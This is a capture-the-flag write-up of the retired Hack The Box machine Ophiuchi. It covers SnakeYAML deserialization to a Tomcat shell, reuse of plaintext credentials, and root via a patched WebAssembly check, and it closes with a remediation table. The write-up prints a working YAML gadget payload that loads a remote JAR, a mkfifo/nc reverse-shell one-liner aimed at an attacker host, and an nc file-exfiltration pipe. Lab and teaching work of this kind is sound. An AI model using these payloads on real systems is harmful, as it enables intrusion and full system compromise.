# HackTheBox — Ophiuchi

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux (Ubuntu)
**Target IP:** 10.10.10.227 *(HTB-assigned, changes per instance)*
**Skills:** SnakeYAML insecure deserialization, Java reverse shell payloads, Tomcat credential discovery, WebAssembly (WASM) binary patching, sudo misconfiguration abuse

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Ophiuchi is a medium-rated Linux machine that starts with a web-based YAML parser vulnerable to a well-known SnakeYAML (Java) insecure deserialization issue, which grants remote code execution as the `tomcat` service user. Credentials left in the Tomcat configuration give SSH access as `admin`. Privilege escalation to root hinges on a sudo-permitted Go program that loads and runs a WebAssembly module — by patching the compiled `.wasm` binary to flip an internal "ready to deploy" check, a attacker-controlled `deploy.sh` script is executed as root.

## Enumeration

### Nmap

```
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
8080/tcp open  http    Apache Tomcat 9.0.38
```

Visiting port 8080 presented an "Online YAML Parser" web page. Testing the input field with a stray quote character triggered an error page that leaked the underlying library: **SnakeYAML**.

## Initial Access

### SnakeYAML Insecure Deserialization

SnakeYAML, a popular Java YAML processing library, has a well-documented deserialization flaw: by default it supports `!!` type tags that let a YAML document instantiate **arbitrary Java classes** during parsing — including classes with dangerous side effects in their constructors. A classic exploitation chain abuses `javax.script.ScriptEngineManager` combined with a `URLClassLoader` to load a remote/local JAR and execute a malicious `ScriptEngineFactory` implementation, achieving remote code execution.

**Step 1 — Confirm the primitive** by submitting YAML that causes the server to reach out to an attacker-controlled HTTP listener:

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://<attacker-ip>/"]
  ]]
]
```

A callback confirmed the deserialization gadget was reachable.

**Step 2 — Build a malicious payload JAR** using the public [`yaml-payload`](https://github.com/artsploit/yaml-payload) proof-of-concept, which ships a `ScriptEngineFactory` implementation whose static initializer runs an arbitrary command:

```bash
git clone https://github.com/artsploit/yaml-payload
# edit AwesomeScriptEngineFactory.java to run the desired command, e.g.:
#   Runtime.getRuntime().exec("bash /tmp/revshell.sh");
javac src/artsploit/AwesomeScriptEngineFactory.java
jar -cvf yaml-payload.jar -C src/ .
```

A reverse shell script (`revshell.sh`) and the compiled `yaml-payload.jar` were placed in a directory served by a local Python web server:

```bash
python3 -m http.server 80
```

An `nc` listener was started to catch the shell, and the following YAML was submitted to the parser to make it load the JAR from the attacker's web server:

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://<attacker-ip>/yaml-payload.jar"]
  ]]
]
```

SnakeYAML fetched and loaded the JAR, instantiating the malicious `ScriptEngineFactory` and executing the embedded command, which fetched and ran the reverse shell script — landing a shell as **`tomcat`**.

### Tomcat Credential Discovery

Enumerating `/opt` (Tomcat's configuration area) revealed `tomcat-users.xml` with plaintext administrator credentials:

```xml
<user username="admin" password="[REDACTED]" roles="manager-gui,admin-gui"/>
```

These credentials were also valid for SSH:

```bash
ssh admin@<target-ip>
```

`user.txt` was retrieved from `admin`'s home directory.

## Privilege Escalation

Running `sudo -l` as `admin` showed:

```
(ALL) NOPASSWD: /usr/bin/go run /opt/wasm-functions/index.go
```

Reading `/opt/wasm-functions/index.go` showed a Go program that:

1. Loads a WebAssembly module, `main.wasm`.
2. Calls the module's exported `info` function.
3. If that function returns `"1"`, the program runs `deploy.sh` via `exec.Command("/bin/sh", "deploy.sh")`.

```go
init := instance.Exports["info"]
result, _ := init()
f := result.String()
if (f != "1") {
    fmt.Println("Not ready to deploy")
} else {
    fmt.Println("Ready to deploy")
    out, err := exec.Command("/bin/sh", "deploy.sh").Output()
    ...
}
```

Running the sudo command directly failed — the `info` function in the stock `main.wasm` returns `"0"`, so `deploy.sh` never executes. Critically, the Go program resolves `main.wasm` and `deploy.sh` **relative to the current working directory**, not an absolute path — meaning both files can be supplied by the user running the command.

### Patching the WebAssembly Module

A copy of `main.wasm` (found both in `/opt/wasm-functions/` and a `backup/` subdirectory) was transferred to the attacker machine over a raw `nc` pipe:

```bash
# attacker
nc -lvnp 9001 > main.wasm
# victim
cat main.wasm | nc <attacker-ip> 9001
```

Using the WebAssembly Binary Toolkit (`wasm2wat` / `wat2wasm`), the binary was disassembled to its human-readable text format, the `info` function's return value was patched from `0` to `1`, and the file was reassembled back into `.wasm` form.

### Exploitation

A working directory (`.lord`) was created under `admin`'s home, and the patched `main.wasm` plus a malicious `deploy.sh` reverse shell script were placed inside it:

```bash
mkdir ~/.lord
cd ~/.lord
# deploy.sh
#!/bin/bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <attacker-ip> 9001 >/tmp/f
```

With an `nc` listener running on the attacker machine, running the sudo command from inside `.lord` caused the Go program to load the patched module (now returning `"1"` for the readiness check) and execute the malicious `deploy.sh` — as **root**:

```bash
sudo /usr/bin/go run /opt/wasm-functions/index.go
```

This caught a root shell, and `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| SnakeYAML insecure deserialization | YAML parser configured to allow unrestricted type instantiation (`Constructor`/global tags) instead of a safe, restricted loader | Use `SafeConstructor` (or SnakeYAML's `SafeLoader`) which only permits a fixed set of safe, built-in types; never deserialize untrusted YAML with the default/global constructor |
| Plaintext credentials in Tomcat config | `tomcat-users.xml` stored an admin password in cleartext, readable by the compromised service account | Restrict file permissions on configuration files; avoid credential reuse between the web service account and OS-level SSH accounts |
| Sudo rule executing attacker-influenced files | `go run` resolves script/module paths relative to the current working directory, and the sudo rule doesn't pin or validate the working directory | Avoid sudo rules on commands that load files by relative path; if elevated execution of a script is required, use absolute, immutable paths and verify file integrity (e.g. checksums) before execution |
| WASM module controls privileged execution path | A readiness check inside an attacker-editable WebAssembly module gates execution of a root-level script | Never let a user-writable artifact (binary, module, or config) control whether a privileged action executes; validate such logic server-side/outside user control, and sign or checksum artifacts that influence privileged code paths |

## Tools Used

- `nmap` — port/service scanning
- [`yaml-payload`](https://github.com/artsploit/yaml-payload) — SnakeYAML deserialization RCE PoC
- `javac` / `jar` — building the malicious payload JAR
- Python's built-in HTTP server — payload hosting
- `netcat` — reverse shell listeners and raw file transfer
- `ssh` — remote access with recovered credentials
- WABT (`wasm2wat`, `wat2wasm`) — WebAssembly disassembly/reassembly for binary patching
